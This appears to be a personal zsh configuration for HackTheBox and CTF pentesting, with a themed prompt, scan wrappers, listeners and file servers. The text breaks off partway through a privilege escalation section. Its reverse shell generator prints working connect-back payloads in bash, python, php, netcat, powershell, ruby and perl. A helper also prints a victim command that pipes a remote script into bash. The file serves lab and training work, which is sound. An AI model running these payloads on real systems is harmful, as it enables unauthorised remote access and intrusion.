# ╔══════════════════════════════════════════════════════════════════════════════╗
# ║           ██████╗ ██╗  ██╗ █████╗ ███╗  ██╗████████╗ ██████╗ ███╗  ███╗    ║
# ║          ██╔════╝ ██║  ██║██╔══██╗████╗ ██║╚══██╔══╝██╔═══██╗████╗████║    ║
# ║          ██║  ███╗███████║███████║██╔██╗██║   ██║   ██║   ██║██╔████╔██║    ║
# ║          ██║   ██║██╔══██║██╔══██║██║╚████║   ██║   ██║   ██║██║╚██╔╝██║    ║
# ║          ╚██████╔╝██║  ██║██║  ██║██║ ╚███║   ██║   ╚██████╔╝██║ ╚═╝ ██║    ║
# ║           ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚══╝   ╚═╝    ╚═════╝ ╚═╝     ╚═╝    ║
# ║                                                                              ║
# ║                    [ PHANTOM SHELL v2.0 - HTB EDITION ]                     ║
# ║              "The quieter you become, the more you can hear."                ║
# ╚══════════════════════════════════════════════════════════════════════════════╝
#
#  Author  : phantom
#  Purpose : HackTheBox / CTF / Pentesting ZSH Config
#  Style   : Cyberpunk Noir — Neon on Void
#  Warning : Unauthorized access is illegal. Use ethically.

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 0 — ENVIRONMENT DETECTION
# ─────────────────────────────────────────────────────────────────────────────

export PHANTOM_VERSION="2.0"
export PHANTOM_CONFIG="$HOME/.config/phantom"
export PHANTOM_TARGET_FILE="$PHANTOM_CONFIG/target"
export PHANTOM_NOTES_DIR="$PHANTOM_CONFIG/notes"
export PHANTOM_LOOT_DIR="$PHANTOM_CONFIG/loot"

# Detect if running as root
[[ $EUID -eq 0 ]] && PHANTOM_ROOT=true || PHANTOM_ROOT=false

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 1 — OH-MY-ZSH CONFIGURATION
# ─────────────────────────────────────────────────────────────────────────────

export ZSH="$HOME/.oh-my-zsh"

# Disable OMZ theme — we use our own
ZSH_THEME=""

# Plugins
plugins=(
    git
    zsh-autosuggestions
    zsh-syntax-highlighting
    colored-man-pages
    command-not-found
    history-substring-search
    extract
    z
    sudo
    web-search
)

# Plugin config
ZSH_AUTOSUGGEST_HIGHLIGHT_STYLE='fg=#4a4a6a'
ZSH_AUTOSUGGEST_STRATEGY=(history completion)

source $ZSH/oh-my-zsh.sh 2>/dev/null || true

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 2 — PHANTOM PROMPT ENGINE
# ─────────────────────────────────────────────────────────────────────────────

# Color palette — Cyberpunk Noir
# Using 256-color and truecolor codes

__c() { printf '\033[38;2;%s;%s;%sm' $1 $2 $3; }  # fg rgb
__b() { printf '\033[48;2;%s;%s;%sm' $1 $2 $3; }  # bg rgb
__R=$'\033[0m'    # reset
__B=$'\033[1m'    # bold
__D=$'\033[2m'    # dim

# Named colors
C_VOID=$'\033[38;2;8;8;16m'         # near-black
C_NEON=$'\033[38;2;0;255;180m'      # neon mint/green
C_PLASMA=$'\033[38;2;180;0;255m'    # electric purple
C_FLAME=$'\033[38;2;255;80;30m'     # hot orange
C_GHOST=$'\033[38;2;100;100;160m'   # muted blue-grey
C_PULSE=$'\033[38;2;0;200;255m'     # electric cyan
C_ACID=$'\033[38;2;200;255;0m'      # acid yellow
C_BLOOD=$'\033[38;2;220;30;60m'     # deep red
C_WHITE=$'\033[38;2;230;230;250m'   # near-white lavender
C_DIM=$'\033[38;2;60;60;90m'        # very dim
C_PINK=$'\033[38;2;255;100;200m'    # hot pink
C_TEAL=$'\033[38;2;0;180;160m'      # teal

# Glyphs
G_ARROW="❯"
G_SKULL="☠"
G_LOCK="🔒"
G_TARGET="⌖"
G_CIRCUIT="⏣"
G_BOLT="⚡"
G_DOT="•"
G_PIPE="│"
G_CROWN="⬡"
G_FLAME="◈"
G_NET="⬡"

# ─── VPN / TUN0 Detection ────────────────────────────────────────────────────

__phantom_vpn_ip() {
    local ip
    ip=$(ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1)
    if [[ -n "$ip" ]]; then
        echo "${C_NEON}${__B}⬡ VPN${__R}${C_DIM}:${__R}${C_PULSE}${ip}${__R}"
    else
        echo "${C_BLOOD}${__B}⬡ VPN${__R}${C_DIM}:${__R}${C_FLAME}OFFLINE${__R}"
    fi
}

# ─── Target IP Tracker ───────────────────────────────────────────────────────

__phantom_target() {
    local t
    mkdir -p "$PHANTOM_CONFIG"
    t=$(cat "$PHANTOM_TARGET_FILE" 2>/dev/null)
    if [[ -n "$t" ]]; then
        echo "${C_FLAME}${__B}${G_TARGET} TGT${__R}${C_DIM}:${__R}${C_ACID}${__B}${t}${__R}"
    else
        echo "${C_DIM}${G_TARGET} TGT${__R}${C_DIM}:---${__R}"
    fi
}

# ─── Git Info ────────────────────────────────────────────────────────────────

__phantom_git() {
    local branch
    branch=$(git symbolic-ref --short HEAD 2>/dev/null) || return
    local dirty=""
    git diff --quiet 2>/dev/null || dirty="${C_FLAME}✗${__R}"
    git diff --cached --quiet 2>/dev/null || dirty="${C_ACID}●${__R}${dirty}"
    echo " ${C_DIM}on${__R} ${C_PLASMA}${__B} ${branch}${__R}${dirty}"
}

# ─── Clock ───────────────────────────────────────────────────────────────────

__phantom_time() {
    echo "${C_GHOST}$(date +'%H:%M:%S')${__R}"
}

# ─── CWD ─────────────────────────────────────────────────────────────────────

__phantom_dir() {
    local dir
    dir=$(print -P '%~')
    echo "${C_WHITE}${__B}${dir}${__R}"
}

# ─── User Badge ──────────────────────────────────────────────────────────────

__phantom_user() {
    if $PHANTOM_ROOT; then
        echo "${C_BLOOD}${__B}${G_SKULL} root${__R}"
    else
        echo "${C_PLASMA}${__B}${G_CIRCUIT} $(whoami)${__R}"
    fi
}

# ─── Exit Code ───────────────────────────────────────────────────────────────

__phantom_exit() {
    local code=$1
    if [[ $code -eq 0 ]]; then
        echo "${C_NEON}${__B}${G_ARROW}${__R}"
    else
        echo "${C_BLOOD}${__B}${G_ARROW}[${code}]${__R}"
    fi
}

# ─── Jobs Badge ──────────────────────────────────────────────────────────────

__phantom_jobs() {
    local j
    j=$(jobs 2>/dev/null | wc -l | tr -d ' ')
    [[ $j -gt 0 ]] && echo " ${C_ACID}${__B}⚙ ${j}${__R}" || echo ""
}

# ─── The Full Prompt ─────────────────────────────────────────────────────────

setopt PROMPT_SUBST

phantom_prompt() {
    local exit_code=$?
    local VPN=$(__phantom_vpn_ip)
    local TGT=$(__phantom_target)
    local USR=$(__phantom_user)
    local DIR=$(__phantom_dir)
    local GIT=$(__phantom_git)
    local TIM=$(__phantom_time)
    local EXT=$(__phantom_exit $exit_code)
    local JBS=$(__phantom_jobs)

    # Top bar separator
    local TOPBAR="${C_DIM}╔══${__R}${C_PLASMA}${__B}[ ${__R}${USR}${C_PLASMA}${__B} ]${__R}${C_DIM}══${__R}${C_DIM}[ ${__R}${VPN}${C_DIM} ]${__R}${C_DIM}══${__R}${C_DIM}[ ${__R}${TGT}${C_DIM} ]${__R}${C_DIM}══${__R}${C_DIM}[ ${__R}${TIM}${__R}${C_DIM} ]${__R}"

    # Middle line
    local MIDBAR="${C_DIM}╠═${__R}  ${DIR}${GIT}${JBS}"

    # Prompt line
    local BOTBAR="${C_DIM}╚═${__R} ${EXT} "

    PROMPT=$'\n'"${TOPBAR}"$'\n'"${MIDBAR}"$'\n'"${BOTBAR}"
}

precmd_functions+=(phantom_prompt)

# Right prompt with last command time
RPROMPT='${C_DIM}%*${__R}'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 3 — STARTUP BANNER
# ─────────────────────────────────────────────────────────────────────────────

phantom_banner() {
    # Only show in interactive shells, not inside tmux panes (optional)
    [[ $- != *i* ]] && return

    local W='\033[38;2;230;230;250m'
    local P='\033[38;2;180;0;255m'
    local N='\033[38;2;0;255;180m'
    local C='\033[38;2;0;200;255m'
    local F='\033[38;2;255;80;30m'
    local G='\033[38;2;60;60;90m'
    local R='\033[0m'
    local B='\033[1m'
    local D='\033[2m'

    local tun_ip=$(ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1)
    local target=$(cat "$PHANTOM_TARGET_FILE" 2>/dev/null || echo "NOT SET")
    local user=$(whoami)
    local hostname=$(hostname)
    local kernel=$(uname -r)
    local date_str=$(date '+%A, %d %B %Y  %H:%M')
    local uptime_str=$(uptime -p 2>/dev/null | sed 's/up //')

    echo ""
    echo -e "${G}  ╔══════════════════════════════════════════════════════════════════╗${R}"
    echo -e "${G}  ║${R}  ${P}${B}██████╗ ██╗  ██╗ █████╗ ███╗  ██╗████████╗ ██████╗ ███╗  ███╗${R}  ${G}║${R}"
    echo -e "${G}  ║${R}  ${P}${B}██╔══██╗██║  ██║██╔══██╗████╗ ██║╚══██╔══╝██╔═══██╗████╗████║${R}  ${G}║${R}"
    echo -e "${G}  ║${R}  ${N}${B}██████╔╝███████║███████║██╔██╗██║   ██║   ██║   ██║██╔████╔██║${R}  ${G}║${R}"
    echo -e "${G}  ║${R}  ${N}${B}██╔═══╝ ██╔══██║██╔══██║██║╚████║   ██║   ██║   ██║██║╚██╔╝██║${R}  ${G}║${R}"
    echo -e "${G}  ║${R}  ${C}${B}██║     ██║  ██║██║  ██║██║ ╚███║   ██║   ╚██████╔╝██║ ╚═╝ ██║${R}  ${G}║${R}"
    echo -e "${G}  ║${R}  ${C}${B}╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚══╝   ╚═╝    ╚═════╝ ╚═╝     ╚═╝${R}  ${G}║${R}"
    echo -e "${G}  ║${R}                                                                  ${G}║${R}"
    echo -e "${G}  ║${R}  ${D}${W}              [ PHANTOM SHELL v${PHANTOM_VERSION} — HTB EDITION ]               ${R}${G}║${R}"
    echo -e "${G}  ╠══════════════════════════════════════════════════════════════════╣${R}"
    echo -e "${G}  ║${R}  ${G}OPERATOR  ${R}${W}${B}${user}@${hostname}${R}$(printf '%*s' $((38 - ${#user} - ${#hostname})) '')${G}║${R}"
    echo -e "${G}  ║${R}  ${G}KERNEL    ${R}${D}${W}${kernel}${R}$(printf '%*s' $((39 - ${#kernel})) '')${G}║${R}"
    echo -e "${G}  ║${R}  ${G}UPTIME    ${R}${D}${W}${uptime_str}${R}$(printf '%*s' $((39 - ${#uptime_str})) '')${G}║${R}"
    echo -e "${G}  ║${R}  ${G}DATE      ${R}${D}${W}${date_str}${R}$(printf '%*s' $((39 - ${#date_str})) '')${G}║${R}"
    echo -e "${G}  ╠══════════════════════════════════════════════════════════════════╣${R}"

    if [[ -n "$tun_ip" ]]; then
        echo -e "${G}  ║${R}  ${N}${B}⬡ VPN      ${R}${N}${tun_ip}${R}$(printf '%*s' $((39 - ${#tun_ip})) '')${G}║${R}"
    else
        echo -e "${G}  ║${R}  ${F}${B}⬡ VPN      ${R}${F}DISCONNECTED — Run: ${W}vpn${R}$(printf '%*s' 19 '')${G}║${R}"
    fi

    if [[ "$target" == "NOT SET" ]]; then
        echo -e "${G}  ║${R}  ${F}⌖ TARGET   ${R}${D}${W}NOT SET — Run: ${W}t <ip>${R}$(printf '%*s' 21 '')${G}║${R}"
    else
        echo -e "${G}  ║${R}  ${F}${B}⌖ TARGET   ${R}${F}${B}${target}${R}$(printf '%*s' $((39 - ${#target})) '')${G}║${R}"
    fi

    echo -e "${G}  ╠══════════════════════════════════════════════════════════════════╣${R}"
    echo -e "${G}  ║${R}  ${D}${W}Type ${R}${N}phantom${R}${D}${W} for command reference.  Stay ethical. Stay sharp.${R}   ${G}║${R}"
    echo -e "${G}  ╚══════════════════════════════════════════════════════════════════╝${R}"
    echo ""
}

phantom_banner

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 4 — TARGET MANAGEMENT
# ─────────────────────────────────────────────────────────────────────────────

# Set current target IP
t() {
    mkdir -p "$PHANTOM_CONFIG"
    if [[ -z "$1" ]]; then
        local current=$(cat "$PHANTOM_TARGET_FILE" 2>/dev/null)
        if [[ -n "$current" ]]; then
            echo -e "${C_PULSE}${__B}Current Target:${__R} ${C_ACID}${current}${__R}"
        else
            echo -e "${C_GHOST}No target set. Usage: t <ip>${__R}"
        fi
        return
    fi
    echo "$1" > "$PHANTOM_TARGET_FILE"
    export TARGET="$1"
    echo -e "\n${C_DIM}╔═══════════════════════════════╗${__R}"
    echo -e "${C_DIM}║${__R}  ${C_FLAME}${__B}⌖ TARGET ACQUIRED${__R}            ${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_ACID}${__B}  $1${__R}$(printf '%*s' $((27 - ${#1})) '')${C_DIM}║${__R}"
    echo -e "${C_DIM}╚═══════════════════════════════╝${__R}\n"
}

# Clear target
tc() {
    rm -f "$PHANTOM_TARGET_FILE"
    unset TARGET
    echo -e "${C_GHOST}Target cleared.${__R}"
}

# Load target into $TARGET variable on shell start
export TARGET=$(cat "$PHANTOM_TARGET_FILE" 2>/dev/null)

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 5 — ENVIRONMENT & PATH
# ─────────────────────────────────────────────────────────────────────────────

export PATH="$PATH:/usr/local/sbin:/usr/sbin:/sbin"
export PATH="$PATH:$HOME/.local/bin"
export PATH="$PATH:/opt/metasploit-framework/bin"
export PATH="$PATH:/usr/share/metasploit-framework"
export PATH="$PATH:/opt/ghidra"
export PATH="$PATH:/opt/pwndbg"
export PATH="$PATH:$HOME/go/bin"
export GOPATH="$HOME/go"

# Wordlist shortcuts
export WL="/usr/share/wordlists"
export ROCKYOU="/usr/share/wordlists/rockyou.txt"
export SECLISTS="/usr/share/seclists"
export DIRBIG="/usr/share/seclists/Discovery/Web-Content/big.txt"
export DIRCOMMON="/usr/share/seclists/Discovery/Web-Content/common.txt"
export SUBDOMAINS="/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"
export USERLIST="/usr/share/seclists/Usernames/top-usernames-shortlist.txt"
export PASSLIST="/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt"

# Editor
export EDITOR="nano"
export VISUAL="nano"

# History
export HISTSIZE=50000
export SAVEHIST=50000
export HISTFILE="$HOME/.zsh_history"

setopt HIST_IGNORE_DUPS
setopt HIST_IGNORE_SPACE
setopt HIST_FIND_NO_DUPS
setopt SHARE_HISTORY
setopt EXTENDED_HISTORY
setopt INC_APPEND_HISTORY

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 6 — HTB WORKSPACE SETUP
# ─────────────────────────────────────────────────────────────────────────────

HTB_DIR="$HOME/HTB"
TOOLS_DIR="$HOME/tools"

# Create a new HTB box workspace
box() {
    local name="${1:-unknown}"
    local boxdir="$HTB_DIR/Machines/$name"
    mkdir -p "$boxdir"/{nmap,loot,exploit,privesc,web,notes}

    cat > "$boxdir/notes/README.md" <<EOF
# HTB — ${name}

## Target Info
- **IP**: \${TARGET:-TBD}
- **OS**: Unknown
- **Difficulty**: Unknown
- **Started**: $(date '+%Y-%m-%d %H:%M')

## Ports & Services
| Port | Service | Version |
|------|---------|---------|
|      |         |         |

## Enumeration
### Nmap
\`\`\`

\`\`\`

## Foothold
TBD

## Privilege Escalation
TBD

## Flags
- **User**: \`\`
- **Root**: \`\`

## Lessons Learned
-
EOF

    echo -e "\n${C_DIM}╔════════════════════════════════════════╗${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}${__B}⬡ BOX WORKSPACE CREATED${__R}               ${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_PULSE}$boxdir${__R}"
    echo -e "${C_DIM}╚════════════════════════════════════════╝${__R}"
    echo -e "  ${C_GHOST}nmap/ loot/ exploit/ privesc/ web/ notes/${__R}\n"
    cd "$boxdir"
}

# Quick cd into a box directory
gobox() {
    local name="$1"
    local d="$HTB_DIR/Machines/$name"
    if [[ -d "$d" ]]; then
        cd "$d"
        echo -e "${C_NEON}→ ${d}${__R}"
    else
        echo -e "${C_BLOOD}Box not found: $name${__R}"
        ls "$HTB_DIR/Machines/" 2>/dev/null
    fi
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 7 — SCANNING FUNCTIONS
# ─────────────────────────────────────────────────────────────────────────────

# Quick full scan
nmap_quick() {
    local ip="${1:-$TARGET}"
    [[ -z "$ip" ]] && echo -e "${C_BLOOD}Usage: nq <ip> OR set target with t <ip>${__R}" && return 1
    echo -e "${C_PULSE}${__B}[*] Quick scan → ${ip}${__R}"
    sudo nmap -sV -sC -O --open -T4 "$ip" -oA "nmap/quick_${ip//./_}"
}

# Full TCP scan
nmap_full() {
    local ip="${1:-$TARGET}"
    [[ -z "$ip" ]] && echo -e "${C_BLOOD}Usage: nf <ip>${__R}" && return 1
    echo -e "${C_PULSE}${__B}[*] Full TCP scan → ${ip}${__R}"
    sudo nmap -p- --open -T4 "$ip" -oA "nmap/full_${ip//./_}"
}

# Deep scan with scripts on specific ports
nmap_deep() {
    local ip="${1:-$TARGET}"
    local ports="${2:-}"
    [[ -z "$ip" ]] && echo -e "${C_BLOOD}Usage: nd <ip> [ports]${__R}" && return 1
    echo -e "${C_PULSE}${__B}[*] Deep scan → ${ip} ${ports:+ports: $ports}${__R}"
    if [[ -n "$ports" ]]; then
        sudo nmap -sV -sC -p "$ports" "$ip" -oA "nmap/deep_${ip//./_}"
    else
        sudo nmap -sV -sC -p- "$ip" -oA "nmap/deep_${ip//./_}"
    fi
}

# UDP scan top 200
nmap_udp() {
    local ip="${1:-$TARGET}"
    echo -e "${C_PULSE}${__B}[*] UDP top-200 → ${ip}${__R}"
    sudo nmap -sU --top-ports 200 "$ip" -oA "nmap/udp_${ip//./_}"
}

# Vulns scan
nmap_vuln() {
    local ip="${1:-$TARGET}"
    echo -e "${C_FLAME}${__B}[!] Vuln scan → ${ip}${__R}"
    sudo nmap -sV --script=vuln "$ip" -oA "nmap/vuln_${ip//./_}"
}

# Aliases for scans
alias nq='nmap_quick'
alias nf='nmap_full'
alias nd='nmap_deep'
alias nu='nmap_udp'
alias nv='nmap_vuln'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 8 — WEB ENUMERATION
# ─────────────────────────────────────────────────────────────────────────────

# Gobuster dir
gbd() {
    local url="${1:-http://$TARGET}"
    local wl="${2:-$DIRCOMMON}"
    echo -e "${C_PULSE}${__B}[*] Gobuster dir → ${url}${__R}"
    gobuster dir -u "$url" -w "$wl" -t 50 -x php,html,txt,js,bak --no-error \
        -o "web/gobuster_$(echo $url | sed 's/[/:.]/_/g').txt"
}

# Gobuster vhost
gbv() {
    local domain="${1}"
    local ip="${2:-$TARGET}"
    [[ -z "$domain" ]] && echo -e "${C_BLOOD}Usage: gbv <domain> [ip]${__R}" && return 1
    echo -e "${C_PULSE}${__B}[*] Gobuster vhost → ${ip} domain: ${domain}${__R}"
    gobuster vhost -u "http://$ip" -w "$SUBDOMAINS" -t 50 \
        --append-domain -o "web/vhost_${domain}.txt"
}

# Gobuster DNS
gbs() {
    local domain="${1}"
    [[ -z "$domain" ]] && echo -e "${C_BLOOD}Usage: gbs <domain>${__R}" && return 1
    echo -e "${C_PULSE}${__B}[*] Gobuster DNS → ${domain}${__R}"
    gobuster dns -d "$domain" -w "$SUBDOMAINS" -t 50 \
        -o "web/dns_${domain}.txt"
}

# Feroxbuster (recursive)
fbust() {
    local url="${1:-http://$TARGET}"
    local wl="${2:-$DIRCOMMON}"
    echo -e "${C_PULSE}${__B}[*] Feroxbuster → ${url}${__R}"
    feroxbuster -u "$url" -w "$wl" -t 50 -x php,html,txt,js \
        -o "web/ferox_$(echo $url | sed 's/[/:.]/_/g').txt"
}

# Nikto
alias nikto_scan='nikto -h "${TARGET:-localhost}" -output web/nikto.txt'

# WhatWeb
alias whatweb_scan='whatweb -v "http://${TARGET:-localhost}"'

# Curl with headers
alias ch='curl -sI'
alias cv='curl -sv'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 9 — REVERSE SHELL GENERATORS
# ─────────────────────────────────────────────────────────────────────────────

# Your listener IP (auto-detect tun0)
myip() {
    ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1 \
    || ip route get 1 2>/dev/null | awk '{print $7; exit}' \
    || echo "127.0.0.1"
}

# Reverse shell cheat sheet
revshell() {
    local ip="${1:-$(myip)}"
    local port="${2:-4444}"

    echo -e "\n${C_DIM}╔══════════════════════════════════════════════════════════════╗${__R}"
    echo -e "${C_DIM}║${__R}  ${C_FLAME}${__B}☠  REVERSE SHELL PAYLOADS${__R}                                 ${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_GHOST}Attacker: ${C_ACID}${ip}:${port}${__R}                                      ${C_DIM}║${__R}"
    echo -e "${C_DIM}╠══════════════════════════════════════════════════════════════╣${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[bash]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1'${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[bash mkfifo]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[python3]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"${ip}\",${port}));[os.dup2(s.fileno(),i) for i in range(3)];pty.spawn(\"/bin/bash\")'${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[python2]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"${ip}\",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[php]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}php -r '\$s=fsockopen(\"${ip}\",${port});\$proc=proc_open(\"/bin/sh -i\",array(0=>\$s,1=>\$s,2=>\$s),\$pipes);'${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[nc traditional]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}nc -e /bin/bash ${ip} ${port}${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[nc openbsd / no -e]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc ${ip} ${port} >/tmp/f${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[powershell]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}powershell -nop -c \"\$c=New-Object Net.Sockets.TCPClient('${ip}',${port});\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};\$sb=([text.encoding]::ASCII).GetBytes('PS > ');while((\$i=\$s.Read(\$b,0,\$b.Length)) -ne 0){\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);\$r=(iex \$d 2>&1|out-string);\$r2=\$r+'\nPS > ';\$rb=([text.encoding]::ASCII).GetBytes(\$r2);\$s.Write(\$rb,0,\$rb.Length);\$s.Flush()}\"${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[ruby]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}ruby -rsocket -e'exit if fork;c=TCPSocket.new(\"${ip}\",${port});loop{c.gets.chomp!;(\$f=IO.popen(\$_,\"r\")){|\$f|\$f.each_line{|l|c.print l}}}'${__R}"
    echo -e "${C_DIM}║${__R}"

    echo -e "${C_DIM}║${__R}  ${C_PLASMA}${__B}[perl]${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}perl -e 'use Socket;\$i=\"${ip}\";\$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(\$p,inet_aton(\$i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'${__R}"
    echo -e "${C_DIM}╚══════════════════════════════════════════════════════════════╝${__R}\n"

    echo -e "${C_ACID}${__B}[LISTENER]${__R} ${C_NEON}nc -lvnp ${port}${__R}   ${C_GHOST}(or: rlwrap nc -lvnp ${port})${__R}\n"
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 10 — SHELL UPGRADE
# ─────────────────────────────────────────────────────────────────────────────

# Print shell upgrade steps
upgrade() {
    echo -e "\n${C_DIM}╔══════════════════════════════════════════════════════╗${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}${__B}SHELL UPGRADE CHEATSHEET${__R}                           ${C_DIM}║${__R}"
    echo -e "${C_DIM}╠══════════════════════════════════════════════════════╣${__R}"
    echo -e "${C_DIM}║${__R}  ${C_PLASMA}Step 1:${__R} Spawn PTY"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  python3 -c 'import pty; pty.spawn(\"/bin/bash\")'${__R}"
    echo -e "${C_DIM}║${__R}  ${C_GHOST}  or: script -qc /bin/bash /dev/null${__R}"
    echo -e "${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_PLASMA}Step 2:${__R} Background shell"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  Ctrl+Z${__R}"
    echo -e "${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_PLASMA}Step 3:${__R} Fix terminal"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  stty raw -echo; fg${__R}"
    echo -e "${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_PLASMA}Step 4:${__R} Set terminal env"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  export TERM=xterm-256color${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  export SHELL=/bin/bash${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  stty rows 38 cols 180${__R}"
    echo -e "${C_DIM}║${__R}"
    echo -e "${C_DIM}║${__R}  ${C_PLASMA}Bonus — rlwrap:${__R}"
    echo -e "${C_DIM}║${__R}  ${C_NEON}  rlwrap nc -lvnp 4444${__R}"
    echo -e "${C_DIM}╚══════════════════════════════════════════════════════╝${__R}\n"
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 11 — LISTENERS & SERVERS
# ─────────────────────────────────────────────────────────────────────────────

# Start listener
listen() {
    local port="${1:-4444}"
    echo -e "${C_FLAME}${__B}[!] Listening on 0.0.0.0:${port} ...${__R}"
    rlwrap nc -lvnp "$port" 2>/dev/null || nc -lvnp "$port"
}
alias l='listen'

# HTTP server
serve() {
    local port="${1:-8080}"
    local dir="${2:-.}"
    echo -e "${C_PULSE}${__B}[*] Serving ${dir} on 0.0.0.0:${port}${__R}"
    python3 -m http.server "$port" --directory "$dir"
}
alias sv='serve'

# SMB server (impacket)
smb() {
    local share="${1:-.}"
    echo -e "${C_PULSE}${__B}[*] SMB share → ${share}${__R}"
    sudo impacket-smbserver share "$share" -smb2support
}

# FTP server
ftpserv() {
    local dir="${1:-.}"
    echo -e "${C_PULSE}${__B}[*] FTP server → ${dir} on :21${__R}"
    python3 -m pyftpdlib -p 21 -w -d "$dir" 2>/dev/null || \
    python3 -m pyftpdlib -p 2121 -w -d "$dir"
}

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 12 — VPN MANAGEMENT
# ─────────────────────────────────────────────────────────────────────────────

vpn() {
    local file="${1}"
    if [[ -z "$file" ]]; then
        echo -e "${C_GHOST}Usage: vpn <file.ovpn>${__R}"
        ls ~/.vpn/*.ovpn 2>/dev/null || echo -e "${C_DIM}No .ovpn files found in ~/.vpn/${__R}"
        return
    fi
    echo -e "${C_NEON}${__B}[*] Connecting VPN → ${file}${__R}"
    sudo openvpn "$file"
}

vpnstatus() {
    local ip=$(ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1)
    if [[ -n "$ip" ]]; then
        echo -e "${C_NEON}${__B}⬡ VPN ACTIVE${__R} ${C_ACID}→ ${ip}${__R}"
    else
        echo -e "${C_BLOOD}${__B}⬡ VPN OFFLINE${__R}"
    fi
}

alias vpns='vpnstatus'

# ─────────────────────────────────────────────────────────────────────────────
# SECTION 13 — PRIVILEGE ESCALATION HELPERS
# ─────────────────────────────────────────────────────────────────────────────

# Download LinPEAS/WinPEAS/LinEnum
getpe() {
    local tool="${1:-linpeas}"
    local ip="${2:-$(myip)}"
    local port="${3:-8080}"

    case "$tool" in
        linpeas)
            echo -e "${C_PULSE}[*] Downloading linpeas.sh${__R}"
            curl -sL https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -o /tmp/linpeas.sh
            chmod +x /tmp/linpeas.sh
            echo -e "${C_NEON}Saved: /tmp/linpeas.sh${__R}"
            echo -e "${C_ACID}Victim cmd: curl http://${ip}:${port}/linpeas.sh | bash${__R}"
            ;;
        winpeas)
            echo -e "${C_PULSE}[*] Downloading winPEASx64.exe${__R}"
            curl -sL https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASx64.exe -o /tmp/winPEASx64.exe
            echo -e "${C_NEON}Saved: /tmp/winPEASx64.exe${__R}"
            ;;
        linenum)
            echo -e "${C_PULSE}[*] Downloading LinEnum.sh${__R}"
